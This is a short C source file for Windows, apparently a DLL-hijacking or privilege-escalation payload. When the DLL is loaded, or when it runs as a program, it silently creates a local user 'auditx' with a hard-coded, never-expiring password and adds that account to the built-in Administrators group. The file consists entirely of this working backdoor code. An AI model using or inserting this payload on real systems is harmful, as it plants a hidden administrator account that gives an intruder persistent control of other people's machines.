#include <windows.h>
#include <lm.h>
#include <sddl.h>

void addMePls() {
    USER_INFO_1 ui;
    ui.usri1_name = (LPWSTR)L"auditx";
    ui.usri1_password = (LPWSTR)L"#Passw0rd!";
    ui.usri1_priv = USER_PRIV_USER;
    ui.usri1_home_dir = NULL;
	ui.usri1_comment = NULL;
    ui.usri1_flags = UF_SCRIPT | UF_DONT_EXPIRE_PASSWD;
    ui.usri1_script_path = NULL;

    DWORD dwError = 0;
    NET_API_STATUS nStatus;
    nStatus = NetUserAdd(NULL, 1, (LPBYTE)&ui, &dwError);
    if (nStatus != NERR_Success && nStatus != NERR_UserExists) {
        return;
    }

    PSID pSid = NULL;
    if (!ConvertStringSidToSidW(L"S-1-5-32-544", &pSid)) {
        return;
    }

    WCHAR nameBuf[256];
    WCHAR domainBuf[256];
    DWORD nameSize = 256;
    DWORD domainNameSize = 256;
    SID_NAME_USE sidType;
    if (!LookupAccountSidW(NULL, pSid, nameBuf, &nameSize, domainBuf, &domainNameSize, &sidType)) {
        DWORD err = GetLastError();
        return;
    }

    LOCALGROUP_MEMBERS_INFO_3 gmi;
    gmi.lgrmi3_domainandname = ui.usri1_name;
    NetLocalGroupAddMembers(NULL, nameBuf, 3, (LPBYTE)&gmi, 1);
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    switch(fdwReason) { 
        case DLL_PROCESS_ATTACH:
            addMePls();
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}

int main() {
	addMePls();
    return 0;
}
